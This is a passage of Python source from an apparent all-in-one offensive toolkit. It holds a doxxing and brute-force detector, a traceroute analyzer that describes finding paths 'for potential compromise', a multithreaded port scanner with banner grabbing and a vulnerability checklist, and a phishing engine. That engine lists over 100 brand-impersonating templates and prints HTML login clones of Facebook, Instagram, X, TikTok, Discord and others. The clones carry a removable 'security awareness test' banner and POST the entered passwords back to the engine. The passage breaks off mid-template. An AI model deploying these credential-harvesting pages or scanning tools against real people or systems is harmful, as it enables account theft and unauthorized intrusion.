                action_taken="Rate limiting recommended"
            )
        return None
    
    def detect_doxx_attempt(self, content: str, source_ip: str) -> Optional[ThreatAlert]:
        """Detect doxxing attempts"""
        # Check for personal information patterns
        patterns = [
            r'\b\d{3}[-.]?\d{3}[-.]?\d{4}\b',  # Phone numbers
            r'\b\d{3}[-.]?\d{2}[-.]?\d{4}\b',  # SSN
            r'\b[\w\.-]+@[\w\.-]+\.\w+\b',      # Email
            r'\b\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}\b',  # IP addresses
        ]
        
        matches = []
        for pattern in patterns:
            if re.search(pattern, content):
                matches.append(pattern)
        
        if len(matches) >= 2:
            return ThreatAlert(
                timestamp=datetime.now().isoformat(),
                threat_type=ThreatType.DOXX.value,
                source_ip=source_ip,
                severity=Severity.HIGH.value,
                description=f"Potential doxxing attempt detected with {len(matches)} personal info patterns",
                action_taken="Content flagged for review"
            )
        return None
    
    def detect_brute_force(self, source_ip: str, target_ip: str, failed_attempts: int, time_window: int) -> Optional[ThreatAlert]:
        """Detect brute force attacks"""
        attempts_per_minute = (failed_attempts / max(1, time_window)) * 60
        
        if attempts_per_minute > 10:
            severity = Severity.CRITICAL.value if attempts_per_minute > 50 else Severity.HIGH.value
            return ThreatAlert(
                timestamp=datetime.now().isoformat(),
                threat_type=ThreatType.BRUTE_FORCE.value,
                source_ip=source_ip,
                severity=severity,
                description=f"Brute force attempt: {attempts_per_minute:.1f} attempts/min from {source_ip}",
                action_taken="Account lockout recommended"
            )
        return None
    
    def analyze_traffic_pattern(self, traffic_data: Dict) -> List[ThreatAlert]:
        """Analyze traffic patterns for threats"""
        alerts = []
        
        # Check for DoS indicators
        if traffic_data.get('packet_rate', 0) > 1000:
            alert = self.detect_dos_attack(
                traffic_data.get('source_ip', 'unknown'),
                traffic_data.get('target_ip', 'unknown'),
                traffic_data.get('packet_rate', 0)
            )
            if alert:
                alerts.append(alert)
        
        # Check for port scan indicators
        if traffic_data.get('unique_ports', 0) > 20:
            alert = self.detect_port_scan(
                traffic_data.get('source_ip', 'unknown'),
                traffic_data.get('target_ip', 'unknown'),
                list(range(traffic_data.get('unique_ports', 0)))
            )
            if alert:
                alerts.append(alert)
        
        return alerts
    
    def get_threat_summary(self) -> Dict:
        """Get summary of detected threats"""
        threats = self.db.get_threats(100)
        
        summary = {
            'total_threats': len(threats),
            'by_type': Counter(),
            'by_severity': Counter(),
            'recent': threats[:5] if threats else []
        }
        
        for threat in threats:
            summary['by_type'][threat.get('threat_type', 'unknown')] += 1
            summary['by_severity'][threat.get('severity', 'unknown')] += 1
        
        summary['by_type'] = dict(summary['by_type'])
        summary['by_severity'] = dict(summary['by_severity'])
        
        return summary

# =====================
# NETWORK PATH ANALYZER
# =====================
class NetworkPathAnalyzer:
    """Analyze network paths and find shortest path for potential compromise"""
    
    def __init__(self, db: DatabaseManager):
        self.db = db
    
    def trace_route(self, target: str) -> Dict[str, Any]:
        """Trace network route to target"""
        result = {
            'success': False,
            'target': target,
            'hops': [],
            'total_hops': 0,
            'output': ''
        }
        
        try:
            # Use traceroute/tracert
            if platform.system().lower() == 'windows':
                cmd = ['tracert', '-d', '-w', '1000', target]
            else:
                cmd = ['traceroute', '-n', '-w', '2', target]
            
            exec_result = CommandExecutor.execute(cmd, timeout=60)
            
            if exec_result['success']:
                output = exec_result['output']
                result['output'] = output
                
                # Parse hops
                lines = output.split('\n')
                for line in lines:
                    hop_match = re.search(r'^\s*(\d+)\s+(\S+)', line)
                    if hop_match:
                        hop_num = int(hop_match.group(1))
                        ip = hop_match.group(2)
                        if ip != '*' and ip != 'Request':
                            result['hops'].append({
                                'hop': hop_num,
                                'ip': ip,
                                'status': 'reachable'
                            })
                        else:
                            result['hops'].append({
                                'hop': hop_num,
                                'ip': '*',
                                'status': 'timeout'
                            })
                
                result['total_hops'] = len(result['hops'])
                result['success'] = True
                
                # Log to database
                self.db.log_network_path(
                    'local',
                    target,
                    {'hops': result['hops']},
                    json.dumps(result['hops'])
                )
            
        except Exception as e:
            result['output'] = str(e)
        
        return result
    
    def find_shortest_path(self, source: str, target: str) -> Dict[str, Any]:
        """Find shortest path for potential compromise"""
        result = {
            'success': False,
            'source': source,
            'target': target,
            'shortest_path': [],
            'alternative_paths': [],
            'total_hops': 0,
            'risk_assessment': {}
        }
        
        try:
            # First trace the actual route
            trace_result = self.trace_route(target)
            
            if trace_result['success']:
                result['shortest_path'] = trace_result['hops']
                result['total_hops'] = trace_result['total_hops']
                
                # Analyze risk at each hop
                risk_factors = []
                for hop in result['shortest_path']:
                    risk = self._assess_hop_risk(hop['ip'])
                    hop['risk'] = risk
                    if risk['level'] in ['high', 'critical']:
                        risk_factors.append(hop)
                
                result['risk_assessment'] = {
                    'total_risky_hops': len(risk_factors),
                    'risk_factors': risk_factors,
                    'overall_risk': 'high' if len(risk_factors) > 2 else 'medium' if len(risk_factors) > 0 else 'low'
                }
                
                result['success'] = True
            
        except Exception as e:
            result['error'] = str(e)
        
        return result
    
    def _assess_hop_risk(self, ip: str) -> Dict:
        """Assess risk level of a network hop"""
        risk = {
            'ip': ip,
            'level': 'unknown',
            'factors': []
        }
        
        try:
            # Check if private IP
            ip_obj = ipaddress.ip_address(ip)
            if ip_obj.is_private:
                risk['level'] = 'low'
                risk['factors'].append('Private network')
            elif ip_obj.is_loopback:
                risk['level'] = 'info'
                risk['factors'].append('Loopback')
            else:
                # Public IP - higher risk
                risk['level'] = 'medium'
                risk['factors'].append('Public network')
            
            # Check if it's a known CDN or cloud provider
            cloud_providers = ['amazonaws', 'azure', 'google', 'cloudflare']
            hostname = ''
            try:
                hostname = socket.gethostbyaddr(ip)[0]
                risk['hostname'] = hostname
                for provider in cloud_providers:
                    if provider in hostname.lower():
                        risk['factors'].append(f'Cloud provider: {provider}')
                        risk['level'] = 'low'
                        break
            except:
                pass
            
        except Exception as e:
            risk['factors'].append(f'Analysis error: {str(e)}')
        
        return risk
    
    def analyze_security_path(self, target: str) -> Dict[str, Any]:
        """Analyze the security path - identify potential attack vectors"""
        result = {
            'target': target,
            'path_analysis': {},
            'attack_vectors': [],
            'recommendations': []
        }
        
        # Trace path
        path = self.trace_route(target)
        
        if path['success']:
            result['path_analysis'] = {
                'total_hops': path['total_hops'],
                'hops': path['hops']
            }
            
            # Identify potential attack vectors
            for i, hop in enumerate(path['hops']):
                if hop['ip'] == '*':
                    result['attack_vectors'].append({
                        'hop': i + 1,
                        'vector': 'filtered_hop',
                        'description': 'Hop is filtered - potential firewall or security device',
                        'risk': 'info'
                    })
                else:
                    # Check if hop might be vulnerable
                    risk = self._assess_hop_risk(hop['ip'])
                    if risk['level'] in ['medium', 'high']:
                        result['attack_vectors'].append({
                            'hop': i + 1,
                            'ip': hop['ip'],
                            'vector': 'network_infrastructure',
                            'description': f'Potential target at hop {i+1}',
                            'risk': risk['level']
                        })
            
            # Generate recommendations
            if path['total_hops'] > 15:
                result['recommendations'].append(
                    'Long path detected - consider using CDN or edge caching'
                )
            
            if any(hop['ip'] == '*' for hop in path['hops']):
                result['recommendations'].append(
                    'Filtered hops detected - security devices may be present'
                )
        
        return result

# =====================
# PORT SCANNER
# =====================
class PortScanner:
    """Advanced port scanning capabilities"""
    
    def __init__(self, db: DatabaseManager):
        self.db = db
        self.common_ports = [
            21, 22, 23, 25, 53, 80, 110, 111, 135, 139, 143, 443, 445,
            993, 995, 1723, 3306, 3389, 5900, 8080, 8443, 8888, 27017
        ]
        
        self.service_map = {
            21: 'FTP', 22: 'SSH', 23: 'Telnet', 25: 'SMTP', 53: 'DNS',
            80: 'HTTP', 110: 'POP3', 111: 'RPC', 135: 'MSRPC',
            139: 'NetBIOS', 143: 'IMAP', 443: 'HTTPS', 445: 'SMB',
            993: 'IMAPS', 995: 'POP3S', 1723: 'PPTP', 3306: 'MySQL',
            3389: 'RDP', 5900: 'VNC', 8080: 'HTTP-Proxy', 8443: 'HTTPS-Alt',
            8888: 'HTTP-Alt', 27017: 'MongoDB'
        }
    
    def scan_port(self, target: str, port: int, timeout: float = 1.0) -> Dict[str, Any]:
        """Scan a single port"""
        result = {
            'port': port,
            'state': 'closed',
            'service': self.service_map.get(port, 'unknown'),
            'version': '',
            'banner': ''
        }
        
        try:
            # Try TCP connection
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(timeout)
            
            start_time = time.time()
            conn_result = sock.connect_ex((target, port))
            response_time = (time.time() - start_time) * 1000  # ms
            
            if conn_result == 0:
                result['state'] = 'open'
                result['response_time'] = f"{response_time:.2f}ms"
                
                # Try to grab banner
                try:
                    sock.send(b"HEAD / HTTP/1.0\r\n\r\n")
                    banner = sock.recv(1024).decode('utf-8', errors='ignore')
                    result['banner'] = banner[:200]
                except:
                    pass
            else:
                result['state'] = 'closed'
            
            sock.close()
            
        except socket.timeout:
            result['state'] = 'filtered'
        except Exception as e:
            result['error'] = str(e)
        
        # Log to database
        self.db.log_port_scan(
            target, port, result['state'],
            result['service'], result['version']
        )
        
        return result
    
    def scan_range(self, target: str, start_port: int, end_port: int, 
                   threads: int = 100) -> List[Dict[str, Any]]:
        """Scan a range of ports"""
        results = []
        ports = list(range(start_port, end_port + 1))
        
        with ThreadPoolExecutor(max_workers=threads) as executor:
            futures = {
                executor.submit(self.scan_port, target, port): port 
                for port in ports
            }
            
            for future in as_completed(futures):
                try:
                    result = future.result()
                    results.append(result)
                except Exception as e:
                    pass
        
        return sorted(results, key=lambda x: x['port'])
    
    def scan_common(self, target: str, threads: int = 100) -> List[Dict[str, Any]]:
        """Scan common ports"""
        results = []
        
        with ThreadPoolExecutor(max_workers=threads) as executor:
            futures = {
                executor.submit(self.scan_port, target, port): port 
                for port in self.common_ports
            }
            
            for future in as_completed(futures):
                try:
                    result = future.result()
                    results.append(result)
                except Exception as e:
                    pass
        
        return sorted(results, key=lambda x: x['port'])
    
    def full_scan(self, target: str, threads: int = 200) -> List[Dict[str, Any]]:
        """Full port scan (1-65535)"""
        return self.scan_range(target, 1, 65535, threads)
    
    def scan_udp(self, target: str, ports: List[int] = None, timeout: float = 2.0) -> List[Dict[str, Any]]:
        """Scan UDP ports"""
        results = []
        ports = ports or [53, 67, 68, 69, 123, 135, 137, 138, 139, 161, 162, 445, 500, 514, 520, 1900, 4500]
        
        for port in ports:
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                sock.settimeout(timeout)
                
                # Send a probe
                sock.sendto(b'\x00' * 8, (target, port))
                
                try:
                    data, addr = sock.recvfrom(1024)
                    results.append({
                        'port': port,
                        'state': 'open',
                        'service': self.service_map.get(port, 'unknown'),
                        'response': data[:100].hex()
                    })
                except socket.timeout:
                    results.append({
                        'port': port,
                        'state': 'open|filtered',
                        'service': self.service_map.get(port, 'unknown')
                    })
                
                sock.close()
                
            except Exception as e:
                results.append({
                    'port': port,
                    'state': 'error',
                    'error': str(e)
                })
        
        return results
    
    def get_vulnerabilities(self, target: str, port: int, service: str) -> List[str]:
        """Check for known vulnerabilities (basic check)"""
        vulnerabilities = []
        
        # Basic vulnerability checks based on service
        vuln_db = {
            'FTP': [
                'Anonymous FTP access may be enabled',
                'FTP is unencrypted - credentials sent in clear text'
            ],
            'Telnet': [
                'Telnet is unencrypted - credentials sent in clear text',
                'Consider replacing with SSH'
            ],
            'SMTP': [
                'Open relay may be possible',
                'User enumeration may be possible'
            ],
            'HTTP': [
                'Unencrypted web traffic - consider HTTPS',
                'Check for outdated server software'
            ],
            'SMB': [
                'Potential for SMB relay attacks',
                'Check for EternalBlue vulnerability'
            ],
            'RDP': [
                'RDP brute force attacks common',
                'Check for BlueKeep vulnerability'
            ],
            'MySQL': [
                'Default credentials may be in use',
                'Check for SQL injection vulnerabilities'
            ],
            'MongoDB': [
                'Unauthenticated access may be enabled',
                'Check for NoSQL injection vulnerabilities'
            ]
        }
        
        if service in vuln_db:
            vulnerabilities.extend(vuln_db[service])
        
        return vulnerabilities

# =====================
# PHISHING ENGINE
# =====================
class PhishingEngine:
    """Advanced phishing capabilities with 100+ templates"""
    
    def __init__(self, db: DatabaseManager):
        self.db = db
        self.server = None
        self.running = False
        self.link_id = None
        self.template = None
        self.port = 8080
        self.templates = self._init_templates()
    
    def _init_templates(self) -> Dict[str, str]:
        """Initialize 100+ phishing templates"""
        templates = {}
        
        # Social Media Templates
        social_media = {
            'facebook': self._facebook_template,
            'instagram': self._instagram_template,
            'twitter': self._twitter_template,
            'tiktok': self._tiktok_template,
            'snapchat': self._snapchat_template,
            'linkedin': self._linkedin_template,
            'reddit': self._reddit_template,
            'pinterest': self._pinterest_template,
            'discord': self._discord_template,
            'telegram': self._telegram_template,
            'whatsapp': self._whatsapp_template,
            'signal': self._signal_template,
            'wechat': self._wechat_template,
            'line': self._line_template,
            'kik': self._kik_template,
            'viber': self._viber_template,
            'skype': self._skype_template,
            'zoom': self._zoom_template,
            'teams': self._teams_template,
            'slack': self._slack_template,
        }
        
        # Email Templates
        email = {
            'gmail': self._gmail_template,
            'yahoo': self._yahoo_template,
            'outlook': self._outlook_template,
            'hotmail': self._hotmail_template,
            'aol': self._aol_template,
            'protonmail': self._protonmail_template,
            'icloud': self._icloud_template,
            'zoho': self._zoho_template,
            'yandex': self._yandex_template,
            'mail_com': self._mail_com_template,
        }
        
        # Financial Templates
        financial = {
            'paypal': self._paypal_template,
            'venmo': self._venmo_template,
            'cashapp': self._cashapp_template,
            'zelle': self._zelle_template,
            'bank_of_america': self._boa_template,
            'wells_fargo': self._wells_fargo_template,
            'chase': self._chase_template,
            'citi': self._citi_template,
            'capital_one': self._capital_one_template,
            'american_express': self._amex_template,
            'coinbase': self._coinbase_template,
            'binance': self._binance_template,
            'kraken': self._kraken_template,
            'metamask': self._metamask_template,
            'robinhood': self._robinhood_template,
        }
        
        # Tech Company Templates
        tech = {
            'google': self._google_template,
            'microsoft': self._microsoft_template,
            'apple': self._apple_template,
            'amazon': self._amazon_template,
            'netflix': self._netflix_template,
            'spotify': self._spotify_template,
            'adobe': self._adobe_template,
            'dropbox': self._dropbox_template,
            'github': self._github_template,
            'gitlab': self._gitlab_template,
            'bitbucket': self._bitbucket_template,
            'cloudflare': self._cloudflare_template,
            'digitalocean': self._digitalocean_template,
            'heroku': self._heroku_template,
            'vercel': self._vercel_template,
            'netlify': self._netlify_template,
        }
        
        # Gaming Templates
        gaming = {
            'steam': self._steam_template,
            'epic_games': self._epic_games_template,
            'playstation': self._playstation_template,
            'xbox': self._xbox_template,
            'nintendo': self._nintendo_template,
            'riot_games': self._riot_games_template,
            'blizzard': self._blizzard_template,
            'ea': self._ea_template,
            'ubisoft': self._ubisoft_template,
            'roblox': self._roblox_template,
            'minecraft': self._minecraft_template,
            'fortnite': self._fortnite_template,
        }
        
        # Shopping Templates
        shopping = {
            'ebay': self._ebay_template,
            'walmart': self._walmart_template,
            'target': self._target_template,
            'best_buy': self._best_buy_template,
            'home_depot': self._home_depot_template,
            'lowes': self._lowes_template,
            'costco': self._costco_template,
            'alibaba': self._alibaba_template,
            'aliexpress': self._aliexpress_template,
            'wish': self._wish_template,
            'etsy': self._etsy_template,
            'shopify': self._shopify_template,
        }
        
        # Travel Templates
        travel = {
            'airbnb': self._airbnb_template,
            'booking': self._booking_template,
            'expedia': self._expedia_template,
            'tripadvisor': self._tripadvisor_template,
            'uber': self._uber_template,
            'lyft': self._lyft_template,
            'delta': self._delta_template,
            'united': self._united_template,
            'american_airlines': self._american_airlines_template,
            'marriott': self._marriott_template,
            'hilton': self._hilton_template,
        }
        
        # Cryptocurrency Templates
        crypto = {
            'bitcoin': self._bitcoin_template,
            'ethereum': self._ethereum_template,
            'solana': self._solana_template,
            'cardano': self._cardano_template,
            'polkadot': self._polkadot_template,
            'chainlink': self._chainlink_template,
            'uniswap': self._uniswap_template,
            'opensea': self._opensea_template,
        }
        
        # Cloud Services
        cloud = {
            'aws': self._aws_template,
            'azure': self._azure_template,
            'gcp': self._gcp_template,
            'oracle_cloud': self._oracle_cloud_template,
            'ibm_cloud': self._ibm_cloud_template,
            'alibaba_cloud': self._alibaba_cloud_template,
        }
        
        # Enterprise Software
        enterprise = {
            'salesforce': self._salesforce_template,
            'hubspot': self._hubspot_template,
            'zendesk': self._zendesk_template,
            'jira': self._jira_template,
            'confluence': self._confluence_template,
            'trello': self._trello_template,
            'asana': self._asana_template,
            'notion': self._notion_template,
            'airtable': self._airtable_template,
            'monday': self._monday_template,
        }
        
        # Combine all
        all_templates = {
            **social_media, **email, **financial, **tech,
            **gaming, **shopping, **travel, **crypto,
            **cloud, **enterprise
        }
        
        # Generate HTML for each
        for name, template_func in all_templates.items():
            templates[name] = template_func()
        
        return templates
    
    # Template generation methods - each returns HTML string
    def _facebook_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Facebook - Log In</title>
<style>body{font-family:Arial,sans-serif;background:#f0f2f5;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:white;border-radius:8px;padding:20px;width:396px;box-shadow:0 2px 4px rgba(0,0,0,0.1)}
.logo{color:#1877f2;font-size:40px;text-align:center;font-weight:bold;margin-bottom:20px}
input{width:100%;padding:14px;margin:10px 0;border:1px solid #dddfe2;border-radius:6px;font-size:17px;box-sizing:border-box}
button{width:100%;padding:14px;background:#1877f2;color:white;border:none;border-radius:6px;font-size:20px;cursor:pointer;font-weight:bold}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}
.footer{margin-top:20px;text-align:center;font-size:14px;color:#1877f2}</style></head>
<body><div class="login-box"><div class="logo">facebook</div>
<form method="POST"><input type="text" name="email" placeholder="Email or phone number" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Log In</button></form>
<div class="footer">Forgot password?</div>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _instagram_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Instagram</title>
<style>body{font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',Roboto;background:#fafafa;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:white;border:1px solid #dbdbdb;border-radius:1px;padding:40px;width:350px}
.logo{font-family:'Billabong','Brush Script MT',cursive;font-size:50px;text-align:center;color:#262626;margin-bottom:30px}
input{width:100%;padding:9px;margin:5px 0;background:#fafafa;border:1px solid #dbdbdb;border-radius:3px;font-size:14px;box-sizing:border-box}
button{width:100%;padding:7px;background:#0095f6;color:white;border:none;border-radius:4px;margin-top:8px;font-weight:bold;cursor:pointer}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">Instagram</div>
<form method="POST"><input type="text" name="username" placeholder="Phone number, username, or email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Log In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _twitter_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>X - Sign In</title>
<style>body{font-family:-apple-system,BlinkMacSystemFont;background:#000;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0;color:#e7e9ea}
.login-box{background:#000;border:1px solid #2f3336;border-radius:16px;padding:48px;width:400px}
.logo{font-size:40px;text-align:center;margin-bottom:30px}
input{width:100%;padding:12px;margin:10px 0;background:#000;border:1px solid #2f3336;color:#e7e9ea;border-radius:4px;font-size:16px;box-sizing:border-box}
button{width:100%;padding:12px;background:#1d9bf0;color:white;border:none;border-radius:9999px;font-size:16px;font-weight:bold;cursor:pointer;margin-top:10px}
.warning{margin-top:30px;padding:12px;background:#1a1a1a;color:#e7e9ea;text-align:center;font-size:12px;border-radius:8px}</style></head>
<body><div class="login-box"><div class="logo">𝕏</div>
<form method="POST"><input type="text" name="username" placeholder="Phone, email, or username" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Next</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _tiktok_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>TikTok</title>
<style>body{font-family:Arial;background:#000;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#000;border-radius:8px;padding:40px;width:400px}
.logo{color:#fff;font-size:32px;text-align:center;margin-bottom:30px}
input{width:100%;padding:12px;margin:10px 0;background:#121212;border:1px solid #333;color:#fff;border-radius:4px;box-sizing:border-box}
button{width:100%;padding:12px;background:#fe2c55;color:#fff;border:none;border-radius:4px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#1a1a1a;color:#fff;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">TikTok</div>
<form method="POST"><input type="text" name="username" placeholder="Phone, email, or username" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Log In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _snapchat_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Snapchat</title>
<style>body{font-family:Arial;background:#fffc00;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:12px;padding:40px;width:350px}
.logo{font-size:32px;text-align:center;margin-bottom:30px;color:#000}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:4px;box-sizing:border-box}
button{width:100%;padding:12px;background:#000;color:#fff;border:none;border-radius:24px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">👻 Snapchat</div>
<form method="POST"><input type="text" name="username" placeholder="Username or email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Log In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _linkedin_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>LinkedIn Login</title>
<style>body{font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',Roboto;background:#f3f2f0;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:white;border-radius:8px;padding:40px 32px;width:400px;box-shadow:0 4px 12px rgba(0,0,0,0.15)}
.logo{color:#0a66c2;font-size:32px;text-align:center;font-weight:bold;margin-bottom:20px}
input{width:100%;padding:14px;margin:10px 0;border:1px solid #666;border-radius:4px;font-size:16px;box-sizing:border-box}
button{width:100%;padding:14px;background:#0a66c2;color:white;border:none;border-radius:28px;font-size:16px;font-weight:bold;cursor:pointer;margin-top:10px}
.warning{margin-top:24px;padding:12px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">LinkedIn</div>
<form method="POST"><input type="text" name="email" placeholder="Email or phone number" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign in</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _reddit_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Reddit - Login</title>
<style>body{font-family:IBM Plex Sans,Arial;background:#dae0e6;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:4px;padding:40px;width:350px}
.logo{color:#ff4500;font-size:32px;text-align:center;font-weight:bold;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ccc;border-radius:4px;box-sizing:border-box}
button{width:100%;padding:12px;background:#ff4500;color:#fff;border:none;border-radius:9999px;font-size:14px;font-weight:bold;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">reddit</div>
<form method="POST"><input type="text" name="username" placeholder="Username" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Log In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _pinterest_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Pinterest</title>
<style>body{font-family:-apple-system,BlinkMacSystemFont;background:#e60023;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:32px;padding:40px;width:350px}
.logo{color:#e60023;font-size:36px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:8px;box-sizing:border-box}
button{width:100%;padding:12px;background:#e60023;color:#fff;border:none;border-radius:24px;font-size:16px;font-weight:bold;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:8px}</style></head>
<body><div class="login-box"><div class="logo">Pinterest</div>
<form method="POST"><input type="text" name="email" placeholder="Email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Log In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _discord_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Discord</title>
<style>body{font-family:Whitney,Helvetica;background:#36393f;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#36393f;border-radius:8px;padding:40px;width:400px;box-shadow:0 2px 10px rgba(0,0,0,0.2)}
.logo{color:#fff;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;background:#202225;border:none;border-radius:4px;color:#fff;font-size:16px;box-sizing:border-box}
button{width:100%;padding:12px;background:#5865f2;color:#fff;border:none;border-radius:4px;font-size:16px;font-weight:bold;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">Discord</div>
<form method="POST"><input type="text" name="email" placeholder="Email or phone number" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Log In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _telegram_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Telegram Web</title>
<style>body{font-family:-apple-system,BlinkMacSystemFont;background:linear-gradient(135deg,#2aabee,#229ed9);display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:12px;padding:40px;width:350px}
.logo{color:#2aabee;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:8px;box-sizing:border-box}
button{width:100%;padding:12px;background:#2aabee;color:#fff;border:none;border-radius:8px;font-size:16px;font-weight:bold;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:8px}</style></head>
<body><div class="login-box"><div class="logo">✈️ Telegram</div>
<form method="POST"><input type="text" name="username" placeholder="Phone number" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _whatsapp_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>WhatsApp Web</title>
<style>body{font-family:Helvetica;background:#075e54;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:12px;padding:40px;width:400px}
.logo{color:#25d366;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:8px;box-sizing:border-box}
button{width:100%;padding:12px;background:#25d366;color:#fff;border:none;border-radius:8px;font-size:16px;font-weight:bold;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:8px}</style></head>
<body><div class="login-box"><div class="logo">WhatsApp</div>
<form method="POST"><input type="text" name="username" placeholder="Phone number" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _signal_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Signal</title>
<style>body{font-family:-apple-system,BlinkMacSystemFont;background:#3a76f0;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:12px;padding:40px;width:350px}
.logo{color:#3a76f0;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:8px;box-sizing:border-box}
button{width:100%;padding:12px;background:#3a76f0;color:#fff;border:none;border-radius:8px;font-size:16px;font-weight:bold;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:8px}</style></head>
<body><div class="login-box"><div class="logo">Signal</div>
<form method="POST"><input type="text" name="username" placeholder="Phone number" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _wechat_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>WeChat</title>
<style>body{font-family:Arial;background:#07c160;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:12px;padding:40px;width:350px}
.logo{color:#07c160;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:8px;box-sizing:border-box}
